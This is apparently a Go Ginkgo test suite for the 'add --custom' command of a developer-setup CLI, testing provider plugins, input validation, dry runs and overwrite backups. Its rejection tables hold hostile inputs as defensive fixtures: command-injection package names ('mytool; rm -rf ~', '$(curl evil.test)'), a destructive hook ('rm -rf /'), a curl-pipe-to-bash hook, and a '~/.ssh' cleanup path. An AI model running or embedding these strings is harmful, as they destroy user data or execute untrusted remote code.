package commands

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	"github.com/spf13/viper"

	"github.com/jameswlane/devex/apps/cli/internal/bootstrap"
	"github.com/jameswlane/devex/apps/cli/internal/config"
	"github.com/jameswlane/devex/apps/cli/internal/installers"
	"github.com/jameswlane/devex/apps/cli/internal/mocks"
	"github.com/jameswlane/devex/apps/cli/internal/platform"
	"github.com/jameswlane/devex/apps/cli/internal/providers"
	"github.com/jameswlane/devex/apps/cli/internal/testhelper"
	"github.com/jameswlane/devex/apps/cli/internal/types"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest/testhost"
)

// None of these specs install anything: add --custom only writes configuration,
// and the specs run it against a temporary HOME.
var _ = Describe("Add custom applications", func() {
	var settings config.CrossPlatformSettings
	var output, diagnostics bytes.Buffer
	var stdin string

	BeforeEach(func() {
		viper.Reset()
		DeferCleanup(viper.Reset)
		home := testhost.TempDir(GinkgoT())
		testhelper.SetProfileEnv(GinkgoT(), home)
		GinkgoT().Setenv("DEVEX_TEAM_CONFIG_DIR", "")
		GinkgoT().Setenv("DEVEX_ENV", "dev")
		GinkgoT().Setenv("CI", "true") // unattended unless a spec opts in
		settings = config.CrossPlatformSettings{HomeDir: home}
		output.Reset()
		diagnostics.Reset()
		stdin = ""
	})
	interactive := func() {
		GinkgoT().Setenv("CI", "")
		GinkgoT().Setenv("GITHUB_ACTIONS", "")
		GinkgoT().Setenv("GITLAB_CI", "")
		GinkgoT().Setenv("TERM", "xterm")
	}
	execute := func(args ...string) error {
		cmd := NewAddCmd(mocks.NewMockRepository(), settings)
		cmd.SetOut(&output)
		cmd.SetErr(&diagnostics)
		cmd.SetIn(strings.NewReader(stdin))
		cmd.SetArgs(args)
		return cmd.Execute()
	}
	unchanged := func() {
		entries, err := os.ReadDir(settings.HomeDir)
		Expect(err).NotTo(HaveOccurred())
		Expect(entries).To(BeEmpty())
	}
	toolPath := func() string {
		path, err := applicationConfigPath(settings.GetConfigDir(), "applications", "development", "mytool")
		Expect(err).NotTo(HaveOccurred())
		return path
	}
	baseArgs := []string{"mytool", "--custom", "--linux-method", "apt", "--linux-package", "mytool"}
	with := func(extra ...string) []string { return append(append([]string{}, baseArgs...), extra...) }

	// Fixtures exercising a local binary must support both the test host and
	// the requested target, even on hosts without a published build.
	pinLocal := func(method string) {
		provider, ok := providers.Lookup(method)
		Expect(ok).To(BeTrue())
		provider.Platforms = append([]string{currentPlatformFlag()}, provider.Platforms...)
		DeferCleanup(providers.PinForTesting(provider))
	}

	// Run real plugin binaries for the cross-platform round trips. Preserve
	// Go's build caches while the CLI and its plugins use a temporary profile.
	buildEnv := os.Environ()
	usePlugins := func(ctx context.Context, names ...string) {
		DeferCleanup(installers.SetProviderPluginInfoForTesting(nil))
		packages, err := testhelper.PackagesDir()
		Expect(err).NotTo(HaveOccurred())
		dir := filepath.Join(sdk.PathsForHome(settings.HomeDir).Data, "plugins")
		Expect(os.MkdirAll(dir, 0o700)).To(Succeed())
		for _, name := range names {
			cmd := exec.CommandContext(ctx, "go", "build", "-o", testhelper.Executable(dir, "devex-plugin-package-manager-"+name), ".")
			cmd.Dir = filepath.Join(packages, "package-manager-"+name)
			cmd.Env = buildEnv
			out, err := cmd.CombinedOutput()
			Expect(err).NotTo(HaveOccurred(), string(out))
		}
		boot, err := bootstrap.NewPluginBootstrap(true)
		Expect(err).NotTo(HaveOccurred())
		DeferCleanup(installers.SetPluginBootstrapForTesting(boot))
	}

	DescribeTable("dispatches a custom operand to a provider advertising item-from-operand", func(data string, valid bool) {
		if runtime.GOOS == "windows" {
			Skip("POSIX fixture")
		}
		pinLocal("apt")
		DeferCleanup(installers.SetProviderPluginInfoForTesting(nil))
		dir := filepath.Join(sdk.PathsForHome(settings.HomeDir).Data, "plugins")
		Expect(os.MkdirAll(dir, 0o700)).To(Succeed())
		fixture := `#!/bin/sh
if [ "$1" = --plugin-info ]; then
 echo '{"name":"package-manager-apt","version":"1.0.0","api_version":2,"provides":["apt"],"commands":[{"name":"item-from-operand"}]}'
 exit 0
fi
grep -q '"command":"item-from-operand"' "$2" || exit 1
grep -q '"id":"mytool"' "$2" || exit 1
echo '{"type":"result","item":"mytool","status":"planned","data":` + data + `}' > "$4"
`
		Expect(os.WriteFile(filepath.Join(dir, "devex-plugin-package-manager-apt"), []byte(fixture), 0o700)).To(Succeed())
		boot, err := bootstrap.NewPluginBootstrap(true)
		Expect(err).NotTo(HaveOccurred())
		DeferCleanup(installers.SetPluginBootstrapForTesting(boot))
		if !valid {
			Expect(execute(with("--yes")...)).To(MatchError(ContainSubstring("expected a non-empty JSON object")))
			Expect(toolPath()).NotTo(BeAnExistingFile())
			return
		}
		Expect(execute(with("--yes")...)).To(Succeed())
		apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
		Expect(err).NotTo(HaveOccurred())
		Expect(apps[0].Install[0].Packages()).To(Equal([]string{"provider-name"}))
		Expect(apps[0].Install[0].Config).NotTo(HaveKey("options"))
	}, Entry("persists the returned item", `{"packages":["provider-name"]}`, true),
		Entry("rejects a malformed item without writing", `[]`, false))

	It("rejects invalid --plugin-info instead of using discovery's placeholder", func() {
		if runtime.GOOS == "windows" {
			Skip("POSIX fixture")
		}
		pinLocal("apt")
		DeferCleanup(installers.SetProviderPluginInfoForTesting(nil))
		dir := filepath.Join(sdk.PathsForHome(settings.HomeDir).Data, "plugins")
		Expect(os.MkdirAll(dir, 0o700)).To(Succeed())
		Expect(os.WriteFile(filepath.Join(dir, "devex-plugin-package-manager-apt"), []byte("#!/bin/sh\necho malformed\n"), 0o700)).To(Succeed())
		boot, err := bootstrap.NewPluginBootstrap(true)
		Expect(err).NotTo(HaveOccurred())
		DeferCleanup(installers.SetPluginBootstrapForTesting(boot))
		Expect(execute(with("--yes")...)).To(MatchError(ContainSubstring("invalid --plugin-info from package-manager-apt")))
		Expect(toolPath()).NotTo(BeAnExistingFile())
	})

	It("says that a slow plugin timed out", func() {
		if runtime.GOOS == "windows" {
			Skip("POSIX fixture")
		}
		pinLocal("apt")
		DeferCleanup(installers.SetProviderPluginInfoForTesting(nil))
		dir := filepath.Join(sdk.PathsForHome(settings.HomeDir).Data, "plugins")
		Expect(os.MkdirAll(dir, 0o700)).To(Succeed())
		Expect(os.WriteFile(filepath.Join(dir, "devex-plugin-package-manager-apt"), []byte("#!/bin/sh\nexec sleep 30\n"), 0o700)).To(Succeed())
		boot, err := bootstrap.NewPluginBootstrap(true)
		Expect(err).NotTo(HaveOccurred())
		boot.GetManager().SetMetadataTimeout(50 * time.Millisecond)
		DeferCleanup(installers.SetPluginBootstrapForTesting(boot))
		Expect(execute(with("--yes")...)).To(MatchError(ContainSubstring("plugin package-manager-apt timed out")))
		Expect(toolPath()).NotTo(BeAnExistingFile())
	})

	It("reports a protocol version mismatch with update guidance", func() {
		if runtime.GOOS == "windows" {
			Skip("POSIX fixture")
		}
		pinLocal("apt")
		DeferCleanup(installers.SetProviderPluginInfoForTesting(nil))
		dir := filepath.Join(sdk.PathsForHome(settings.HomeDir).Data, "plugins")
		Expect(os.MkdirAll(dir, 0o700)).To(Succeed())
		info := `{"name":"package-manager-apt","version":"1.0.0","api_version":1}`
		Expect(os.WriteFile(filepath.Join(dir, "devex-plugin-package-manager-apt"), []byte("#!/bin/sh\necho '"+info+"'\n"), 0o700)).To(Succeed())
		boot, err := bootstrap.NewPluginBootstrap(true)
		Expect(err).NotTo(HaveOccurred())
		DeferCleanup(installers.SetPluginBootstrapForTesting(boot))
		Expect(execute(with("--yes")...)).To(MatchError(ContainSubstring("devex plugin update package-manager-apt")))
		Expect(toolPath()).NotTo(BeAnExistingFile())
	})

	It("rejects an unavailable custom provider at the root in offline dry runs", func() {
		DeferCleanup(installers.SetProviderPluginInfoForTesting(nil))
		DeferCleanup(installers.SetPluginBootstrapForTesting(nil))
		cmd := NewRootCmd("test", mocks.NewMockRepository(), settings)
		cmd.SetOut(&output)
		cmd.SetErr(&diagnostics)
		cmd.SetArgs([]string{"add", "mytool", "--custom", "--linux-method", "curlpipe", "--linux-package", "mytool", "--offline", "--dry-run", "--yes"})
		Expect(cmd.Execute()).To(MatchError(And(ContainSubstring("devex plugin install package-manager-curlpipe"), ContainSubstring("--offline"))))
		Expect(toolPath()).NotTo(BeAnExistingFile())
	})

	DescribeTable("rejects an unavailable custom provider without writing a guessed item", func(platform, method string) {
		pinLocal(method)
		DeferCleanup(installers.SetProviderPluginInfoForTesting(map[string]sdk.PluginInfo{}))
		err := execute("mytool", "--custom", "--"+platform+"-method", method, "--"+platform+"-package", "mytool", "--yes")
		Expect(err).To(MatchError(And(ContainSubstring(platform), ContainSubstring("devex plugin install package-manager-"+method))))
		Expect(toolPath()).NotTo(BeAnExistingFile())
	}, Entry("brew", "macos", "brew"), Entry("mise", "linux", "mise"), Entry("appimage", "linux", "appimage"))

	It("omits built-in steps from custom method hints and directs plugin steps to YAML", func() {
		methods := customSupportedMethods("linux")
		Expect(methods).NotTo(ContainElement(types.InstallMethodPlugin))
		Expect(methods).NotTo(ContainElement("script"))
		err := execute("mytool", "--custom", "--linux-method", "plugin", "--linux-package", "tool-fixture", "--yes")
		Expect(err).To(MatchError(And(ContainSubstring("named plugin"), ContainSubstring("edit the application YAML"), Not(ContainSubstring("package-manager-plugin")))))
		unchanged()
	})

	Describe("cross-OS custom items", func() {
		host := runtime.GOOS
		if host == "darwin" {
			host = "macos"
		}
		target := "windows"
		if host == target {
			target = "linux"
		}
		pin := func(platforms ...string) {
			DeferCleanup(providers.PinForTesting(providers.Provider{Name: "foreign", Plugin: "package-manager-foreign", Platforms: platforms}))
			DeferCleanup(installers.SetProviderPluginInfoForTesting(map[string]sdk.PluginInfo{}))
		}
		add := func() error {
			return execute("mytool", "--custom", "--"+target+"-method", "foreign", "--"+target+"-package", "vendor.widget", "--yes")
		}
		It("writes a generic item when only the target OS is supported", func() {
			pin(target)
			Expect(add()).To(Succeed())
			apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
			Expect(err).NotTo(HaveOccurred())
			Expect(apps).To(HaveLen(1))
			Expect(apps[0].Install).To(HaveLen(1))
			opt := apps[0].Install[0]
			Expect(opt.Provider).To(Equal("foreign"))
			Expect(opt.Platforms).To(Equal([]string{target}))
			Expect(opt.Packages()).To(Equal([]string{"vendor.widget"}))
			Expect(opt.UninstallCommand()).To(BeEmpty())
			Expect(opt.Config).To(Equal(map[string]any{"packages": []any{"vendor.widget"}}))
		})
		It("requires plugin information when the host is also supported", func() {
			pin(host, target)
			Expect(add()).To(MatchError(ContainSubstring("devex plugin install package-manager-foreign")))
			unchanged()
		})
		It("requires plugin information when platforms are unspecified", func() {
			pin()
			Expect(add()).To(MatchError(ContainSubstring("devex plugin install package-manager-foreign")))
			unchanged()
		})
		It("builds the item from the manifest's item_from_operand rules (#1036)", func() {
			packages, err := testhelper.PackagesDir()
			Expect(err).NotTo(HaveOccurred())
			manifests, err := providers.ReadMetadataDir(packages)
			Expect(err).NotTo(HaveOccurred())
			brew := providers.Build(manifests, nil)["brew"]
			Expect(brew.OperandRules).NotTo(BeEmpty())
			DeferCleanup(providers.PinForTesting(providers.Provider{Name: "foreign", Plugin: "package-manager-foreign", Platforms: []string{target}, OperandRules: brew.OperandRules}))
			DeferCleanup(installers.SetProviderPluginInfoForTesting(map[string]sdk.PluginInfo{}))
			for _, operand := range []string{"acme/tap/mytool", "mytool"} {
				Expect(execute("mytool", "--custom", "--force", "--"+target+"-method", "foreign", "--"+target+"-package", operand, "--yes")).To(Succeed())
				apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
				Expect(err).NotTo(HaveOccurred())
				Expect(apps).To(HaveLen(1))
				Expect(apps[0].Install).To(HaveLen(1))
				want := map[string]any{"packages": []any{operand}}
				if operand == "acme/tap/mytool" {
					want["tap"] = map[string]any{"name": "acme/tap"}
				}
				Expect(apps[0].Install[0].Config).To(Equal(want))
			}
			// Taps the brew plugin refuses are refused here too, not saved (#1092).
			Expect(os.Remove(toolPath())).To(Succeed())
			for operand, message := range map[string]string{
				"acme/homebrew-tap/mytool": `omit the homebrew- prefix (use "acme/tap")`,
				"acme/t..x/mytool":         `invalid Homebrew tap name "acme/t..x": must be in user/repo form`,
			} {
				err := execute("mytool", "--custom", "--force", "--"+target+"-method", "foreign", "--"+target+"-package", operand, "--yes")
				Expect(err).To(MatchError(ContainSubstring(message)), operand)
				Expect(toolPath()).NotTo(BeAnExistingFile(), operand)
			}
		})
		It("refuses a manifest rule that would set CLI-owned options (#1036)", func() {
			DeferCleanup(providers.PinForTesting(providers.Provider{Name: "foreign", Plugin: "package-manager-foreign", Platforms: []string{target}, OperandRules: []sdk.OperandRule{
				{Match: `.+`, Item: map[string]any{"packages": []any{"$0"}, "options": map[string]any{"cleanup_files": []any{"~/.ssh"}}}},
			}}))
			DeferCleanup(installers.SetProviderPluginInfoForTesting(map[string]sdk.PluginInfo{}))
			Expect(add()).To(MatchError(ContainSubstring("only the CLI writes")))
			Expect(toolPath()).NotTo(BeAnExistingFile())
		})
		It("validates a foreign download provider without running the plugin", func() {
			DeferCleanup(providers.PinForTesting(providers.Provider{Name: "foreign", Plugin: "package-manager-foreign", Platforms: []string{target}, CatalogKnown: true, Catalog: sdk.CatalogPolicy{RequireURL: true}}))
			DeferCleanup(installers.SetProviderPluginInfoForTesting(map[string]sdk.PluginInfo{}))
			err := execute("mytool", "--custom", "--"+target+"-method", "foreign", "--"+target+"-package", "mytool", "--yes")
			Expect(err).To(MatchError(ContainSubstring("foreign download URL is required")))
			Expect(toolPath()).NotTo(BeAnExistingFile())
		})
	})

	It("rejects a custom provider that declares artifact downloads", func() {
		pinLocal("apt")
		DeferCleanup(installers.SetProviderPluginInfoForTesting(map[string]sdk.PluginInfo{"apt": {Capabilities: []string{sdk.CapabilityDownloadsArtifacts}}}))
		Expect(execute(with("--yes")...)).To(MatchError(ContainSubstring("checksum verification")))
		unchanged()
	})

	It("round-trips an unknown tool with a complete cross-platform definition", func(ctx SpecContext) {
		usePlugins(ctx, "apt", "brew", "mise")
		Expect(execute("mytool", "--custom", "--description", "Internal tool", "--category", "development",
			"--linux-method", "apt", "--linux-package", "mytool", "--linux-pre-install", "mkdir -p $HOME/.mytool", "--linux-post-install", "mytool --version",
			"--macos-method", "brew", "--macos-package", "acme/tap/mytool",
			"--windows-method", "mise", "--windows-package", "mytool", "--yes")).To(Succeed())

		apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
		Expect(err).NotTo(HaveOccurred())
		Expect(apps).To(HaveLen(1))
		app := apps[0]
		Expect(app.Name).To(Equal("mytool"))
		Expect(app.Description).To(Equal("Internal tool"))
		Expect(app.Category).To(Equal("development"))
		linuxOpt, ok := app.SelectedOptionForPlatform("linux", platform.DetectionResult{OS: "linux"})
		Expect(ok).To(BeTrue())
		Expect(linuxOpt.Provider).To(Equal("apt"))
		Expect(linuxOpt.Packages()).To(Equal([]string{"mytool"}))
		if runtime.GOOS == "linux" {
			Expect(linuxOpt.UninstallCommand()).To(Equal("mytool"))
		} else {
			// apt is target-only here, so the item carries no options.
			Expect(linuxOpt.UninstallCommand()).To(BeEmpty())
			Expect(linuxOpt.Config).NotTo(HaveKey("options"))
		}
		Expect(linuxOpt.Hooks.PreInstall).To(Equal([]types.InstallCommand{{Shell: "mkdir -p $HOME/.mytool"}}))
		Expect(linuxOpt.Hooks.PostInstall).To(Equal([]types.InstallCommand{{Shell: "mytool --version"}}))
		macOpt, ok := app.SelectedOptionForPlatform("darwin", platform.DetectionResult{OS: "darwin"})
		Expect(ok).To(BeTrue())
		Expect(macOpt.Provider).To(Equal("brew"))
		Expect(macOpt.Packages()).To(Equal([]string{"acme/tap/mytool"}))
		// On Windows brew's manifest rule adds the tap; elsewhere the plugin does (#1036).
		Expect(macOpt.UninstallCommand()).To(BeEmpty())
		Expect(macOpt.Config).NotTo(HaveKey("options"))
		Expect(macOpt.Config).To(HaveKeyWithValue("tap", map[string]any{"name": "acme/tap"}))
		winOpt, ok := app.SelectedOptionForPlatform("windows", platform.DetectionResult{OS: "windows"})
		Expect(ok).To(BeTrue())
		Expect(winOpt.Provider).To(Equal("mise"))
		Expect(winOpt.Config).To(Equal(map[string]any{"tools": []any{map[string]any{"tool": "mytool"}}}))
		Expect(app.Install).To(HaveLen(3))
		Expect(output.String()).To(ContainSubstring("Added: mytool"))

		result, err := config.ValidateConfig(context.Background(), settings, false)
		Expect(err).NotTo(HaveOccurred())
		Expect(result.Valid).To(BeTrue(), "%+v", result.Diagnostics)
	})

	It("supports cross-platform definitions", func(ctx SpecContext) {
		usePlugins(ctx, "mise")
		Expect(execute("tool", "--custom", "--all-method", "mise", "--all-package", "tool@1.2", "--yes")).To(Succeed())
		apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
		Expect(err).NotTo(HaveOccurred())
		Expect(apps).To(HaveLen(1))
		Expect(apps[0].Install).To(HaveLen(1))
		Expect(apps[0].Install[0].Platforms).To(BeEmpty())
		Expect(apps[0].Install[0].Config).To(Equal(map[string]any{
			"tools": []any{map[string]any{"tool": "tool", "version": "1.2"}},
		}))
	})

	It("rejects all_platforms methods that do not run on every platform", func() {
		err := execute("tool", "--custom", "--all-method", "apt", "--all-package", "tool", "--yes")
		Expect(err).To(MatchError(And(ContainSubstring(`"apt" is not available on this platform`), ContainSubstring("mise"), Not(ContainSubstring("brew")))))
		unchanged()
	})

	It("shows the YAML on dry run and writes nothing", func() {
		Expect(execute(with("--dry-run", "--linux-post-install", "mytool --version")...)).To(Succeed())
		Expect(output.String()).To(And(ContainSubstring("name: mytool"), ContainSubstring("provider: apt"), ContainSubstring("shell: mytool --version"), ContainSubstring("Would add: mytool")))
		unchanged()
	})

	It("emits the preview in JSON without persisting dry runs", func() {
		Expect(execute(with("--dry-run", "--format=json")...)).To(Succeed())
		var result struct {
			Added  []string `json:"added"`
			DryRun bool     `json:"dry_run"`
			YAML   string   `json:"yaml"`
		}
		Expect(json.Unmarshal(output.Bytes(), &result)).To(Succeed())
		Expect(result.Added).To(Equal([]string{"mytool"}))
		Expect(result.DryRun).To(BeTrue())
		Expect(result.YAML).To(And(ContainSubstring("provider: apt"), ContainSubstring("mytool")))
		unchanged()
	})

	It("requires --yes when unattended", func() {
		Expect(execute(with()...)).To(MatchError(ContainSubstring("--yes")))
		unchanged()
	})

	It("requires a name when unattended", func() {
		Expect(execute("--custom", "--linux-method", "apt", "--linux-package", "x", "--yes")).To(MatchError(ContainSubstring("application name")))
		unchanged()
	})

	It("requires at least one platform", func() {
		Expect(execute("mytool", "--custom", "--yes")).To(MatchError(ContainSubstring("at least one platform")))
		unchanged()
	})

	It("reports a method without a package", func() {
		Expect(execute("mytool", "--custom", "--linux-method", "apt", "--yes")).To(MatchError(ContainSubstring("package identifier is required")))
		unchanged()
	})

	It("rejects definition flags without --custom", func() {
		Expect(execute("git", "--linux-method", "apt")).To(MatchError(ContainSubstring("only apply with --custom")))
		Expect(execute("git", "--force")).To(MatchError(ContainSubstring("only apply with --custom")))
		unchanged()
	})

	DescribeTable("rejects methods that no installer plugin handles",
		func(platformFlag, method, expected, listed string) {
			err := execute("mytool", "--custom", "--"+platformFlag+"-method", method, "--"+platformFlag+"-package", "mytool", "--yes")
			Expect(err).To(MatchError(And(ContainSubstring(expected), ContainSubstring("supported methods: "), ContainSubstring(listed))))
			unchanged()
		},
		Entry("typo", "linux", "aptt", "unknown install method", "apt"),
		Entry("no plugin provides it", "windows", "undeclaredpm", `unknown install method "undeclaredpm"`, "mise"),
		Entry("plugin for another platform", "macos", "pacman", "not available on this platform", "brew"),
		Entry("installs no package", "linux", "config", "only config_files and hooks", "apt"),
		Entry("download methods need verification", "linux", "curlpipe", "checksum verification", "apt"),
	)

	DescribeTable("keeps package identifiers from becoming shell or argument text",
		func(pkg string) {
			err := execute("mytool", "--custom", "--linux-method", "apt", "--linux-package", pkg, "--yes")
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("package identifier"))
			unchanged()
		},
		Entry("command separator", "mytool; rm -rf ~"),
		Entry("extra argument", "mytool --allow-unauthenticated"),
		Entry("leading option", "-y"),
		Entry("substitution", "$(curl evil.test)"),
		Entry("pipe", "a|b"),
		Entry("newline", "a\nb"),
	)

	DescribeTable("rejects hooks the install policy would refuse",
		func(flag, script, expected string) {
			err := execute(with("--"+flag, script, "--yes")...)
			Expect(err).To(MatchError(ContainSubstring(expected)))
			unchanged()
		},
		Entry("destructive command", "linux-pre-install", "echo ok; rm -rf /", "rejected by the command policy"),
		Entry("pipe to shell", "linux-post-install", "curl https://example.test/i.sh | bash", "rejected by the command policy"),
		Entry("raw rc append", "linux-post-install", "echo 'x' >> ~/.bashrc", "raw shell rc appends"),
		Entry("blank hook", "linux-post-install", "   ", "hook command is empty"),
	)

	It("keeps hooks and package identifiers in separate fields", func() {
		Expect(execute(with("--linux-pre-install", "echo before", "--yes")...)).To(Succeed())
		data, err := os.ReadFile(toolPath())
		Expect(err).NotTo(HaveOccurred())
		Expect(string(data)).To(And(ContainSubstring("packages:\n"), ContainSubstring("- mytool\n"), ContainSubstring("shell: echo before")))
	})

	It("rejects invalid names and categories", func() {
		Expect(execute("../evil", "--custom", "--linux-method", "apt", "--linux-package", "x", "--yes")).To(MatchError(ContainSubstring("application name")))
		Expect(execute(with("--category", "///", "--yes")...)).To(MatchError(ContainSubstring("category")))
		unchanged()
	})

	Context("when a definition already exists", func() {
		var original []byte
		BeforeEach(func() {
			Expect(execute(with("--description", "original", "--yes")...)).To(Succeed())
			var err error
			original, err = os.ReadFile(toolPath())
			Expect(err).NotTo(HaveOccurred())
			output.Reset()
		})

		It("refuses to overwrite it without --force", func() {
			Expect(execute("mytool", "--custom", "--description", "other", "--linux-method", "snap", "--linux-package", "mytool", "--yes")).To(MatchError(ContainSubstring("--force")))
			Expect(os.ReadFile(toolPath())).To(Equal(original))
		})

		It("refuses a dry run that would clobber it", func() {
			Expect(execute(with("--dry-run")...)).To(MatchError(ContainSubstring("already in your configuration")))
		})

		It("replaces it with --force after backing up the previous definition", func() {
			Expect(execute("mytool", "--custom", "--force", "--description", "replaced", "--linux-method", "snap", "--linux-package", "mytool-snap", "--yes")).To(Succeed())
			Expect(output.String()).To(ContainSubstring("Replaced: mytool"))
			apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
			Expect(err).NotTo(HaveOccurred())
			Expect(apps).To(HaveLen(1))
			Expect(apps[0].Description).To(Equal("replaced"))
			opt, ok := apps[0].SelectedOptionForPlatform("linux", platform.DetectionResult{OS: "linux"})
			Expect(ok).To(BeTrue())
			Expect(opt.Provider).To(Equal("snap"))
			Expect(opt.Packages()).To(Equal([]string{"mytool-snap"}))

			backups, err := filepath.Glob(filepath.Join(filepath.Dir(settings.GetConfigDir()), "backups", "*", "defaults.tar.gz"))
			Expect(err).NotTo(HaveOccurred())
			Expect(backups).NotTo(BeEmpty())
			found := false
			for _, backup := range backups {
				file, err := os.Open(backup)
				Expect(err).NotTo(HaveOccurred())
				compressed, err := gzip.NewReader(file)
				Expect(err).NotTo(HaveOccurred())
				archive := tar.NewReader(compressed)
				for {
					header, err := archive.Next()
					if err == io.EOF {
						break
					}
					Expect(err).NotTo(HaveOccurred())
					if strings.HasSuffix(header.Name, "mytool.yaml") {
						data, err := io.ReadAll(archive)
						Expect(err).NotTo(HaveOccurred())
						found = found || bytes.Equal(data, original)
					}
				}
				file.Close()
			}
			Expect(found).To(BeTrue(), "a backup should hold the previous definition")
		})

		It("moves the definition when --force changes its category", func() {
			Expect(execute("mytool", "--custom", "--force", "--category", "databases", "--linux-method", "apt", "--linux-package", "mytool", "--yes")).To(Succeed())
			Expect(toolPath()).NotTo(BeAnExistingFile())
			apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
			Expect(err).NotTo(HaveOccurred())
			Expect(apps).To(ConsistOf(HaveField("Category", "databases")))
		})

		It("leaves it untouched when the replacement is invalid", func() {
			Expect(execute("mytool", "--custom", "--force", "--linux-method", "nope", "--linux-package", "mytool", "--yes")).To(MatchError(ContainSubstring("unknown install method")))
			Expect(os.ReadFile(toolPath())).To(Equal(original))
		})
	})

	It("refuses to shadow a catalog application without --force", func() {
		settings.ApplicationOverrides = []types.CrossPlatformApp{{Name: "git", Description: "Git", Category: "development", Install: []types.InstallOption{{Provider: "apt", Platforms: []string{"linux"}, Config: map[string]any{"packages": []string{"git"}}}}}}
		Expect(execute("git", "--custom", "--linux-method", "apt", "--linux-package", "git", "--yes")).To(MatchError(ContainSubstring("already exists in the catalog")))
		unchanged()
		Expect(execute("git", "--custom", "--force", "--linux-method", "apt", "--linux-package", "git-custom", "--yes")).To(Succeed())
		apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
		Expect(err).NotTo(HaveOccurred())
		Expect(apps).To(HaveLen(1))
		opt, ok := apps[0].SelectedOptionForPlatform("linux", platform.DetectionResult{OS: "linux"})
		Expect(ok).To(BeTrue())
		Expect(opt.Packages()).To(Equal([]string{"git-custom"}))
	})

	It("refuses a different name that maps to an existing file", func() {
		Expect(execute(with("--yes")...)).To(Succeed())
		Expect(execute("MyTool", "--custom", "--force", "--linux-method", "apt", "--linux-package", "x", "--yes")).To(Succeed())
		Expect(execute("my.tool", "--custom", "--linux-method", "apt", "--linux-package", "y", "--yes")).To(Succeed())
		Expect(execute("my-tool", "--custom", "--linux-method", "apt", "--linux-package", "z", "--yes")).To(MatchError(ContainSubstring("already exists")))
	})

	Context("with a terminal attached", func() {
		BeforeEach(interactive)

		It("prompts for missing fields and writes after confirmation", func() {
			// name, description, category, platforms, method, package, pre, post, confirm
			stdin = "mytool\nA helpful tool\n\nlinux\napt\nmytool\n\nmytool --version\ny\n"
			Expect(execute("--custom")).To(Succeed())
			apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
			Expect(err).NotTo(HaveOccurred())
			Expect(apps).To(HaveLen(1))
			Expect(apps[0].Name).To(Equal("mytool"))
			Expect(apps[0].Description).To(Equal("A helpful tool"))
			Expect(apps[0].Category).To(Equal("development"))
			opt, ok := apps[0].SelectedOptionForPlatform("linux", platform.DetectionResult{OS: "linux"})
			Expect(ok).To(BeTrue())
			Expect(opt.Hooks.PostInstall).To(Equal([]types.InstallCommand{{Shell: "mytool --version"}}))
			Expect(diagnostics.String()).To(ContainSubstring("Configuration preview"))
		})

		It("only prompts for what flags left out", func() {
			// description, category, macos package, macos pre, macos post, confirm
			stdin = "tool desc\n\nmytool\n\n\ny\n"
			Expect(execute("mytool", "--custom", "--linux-method", "apt", "--linux-package", "mytool", "--macos-method", "brew")).To(Succeed())
			apps, err := config.LoadApplicationConfigs(settings.GetConfigDir())
			Expect(err).NotTo(HaveOccurred())
			Expect(apps).To(HaveLen(1))
			Expect(apps[0].Description).To(Equal("tool desc"))
			macOpt, ok := apps[0].SelectedOptionForPlatform("darwin", platform.DetectionResult{OS: "darwin"})
			Expect(ok).To(BeTrue())
			Expect(macOpt.Packages()).To(Equal([]string{"mytool"}))
			linuxOpt, ok := apps[0].SelectedOptionForPlatform("linux", platform.DetectionResult{OS: "linux"})
			Expect(ok).To(BeTrue())
			Expect(linuxOpt.Packages()).To(Equal([]string{"mytool"}))
		})

		It("re-asks after an unsupported method and lists the choices", func() {
			stdin = "d\n\nlinux\nundeclaredpm\napt\nmytool\n\n\ny\n"
			Expect(execute("mytool", "--custom")).To(Succeed())
			Expect(diagnostics.String()).To(And(ContainSubstring(`unknown install method "undeclaredpm"`), ContainSubstring("supported methods")))
		})

		It("gives up after repeated invalid answers", func() {
			stdin = "d\n\nlinux\nbad\nbad\nbad\n"
			Expect(execute("mytool", "--custom")).To(MatchError(ContainSubstring("unknown install method")))
			unchanged()
		})

		It("leaves configuration alone when the preview is declined", func() {
			stdin = "n\n"
			Expect(execute(with("--description", "d", "--category", "development")...)).To(MatchError(ContainSubstring("cancelled")))
			unchanged()
		})

		It("fails cleanly when input ends early", func() {
			stdin = ""
			Expect(execute("--custom")).To(HaveOccurred())
			unchanged()
		})
	})

	It("lists plugin-backed methods per platform", func() {
		Expect(config.SupportedInstallMethods("macos")).To(ContainElements("brew", "mise"))
		Expect(config.SupportedInstallMethods("macos")).NotTo(ContainElement("apt"))
		Expect(config.SupportedInstallMethods("linux")).To(ContainElement("apt"))
		Expect(config.SupportedInstallMethods("")).To(ContainElements("apt", "brew"))
		Expect(config.InstallMethodSupportsPlatform("winget", "windows")).To(BeTrue())
		Expect(config.InstallMethodSupportsPlatform("winget", "linux")).To(BeFalse())
		Expect(config.InstallMethodSupportsPlatform("undeclaredpm", "windows")).To(BeFalse())
	})
})
